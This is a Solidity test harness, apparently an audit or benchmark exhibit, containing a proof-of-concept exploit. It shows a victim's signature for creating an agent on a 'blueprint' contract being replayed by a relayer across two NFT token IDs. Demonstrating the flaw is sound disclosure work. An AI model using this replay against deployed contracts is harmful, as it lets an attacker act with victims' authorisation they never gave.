// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_mistake", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);

        blueprint.addWhitelistAddress(signer);
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        bytes32 pid = keccak256("proj-l06");
        string memory prop = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First use of the signature with tokenId 1
        vm.prank(relayer);
        blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 1, sig);

        // Replay the same signature with tokenId 2
        bool ok;
        vm.prank(relayer);
        try blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 2, sig) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "signature replay across tokenIds blocked");
    }
}
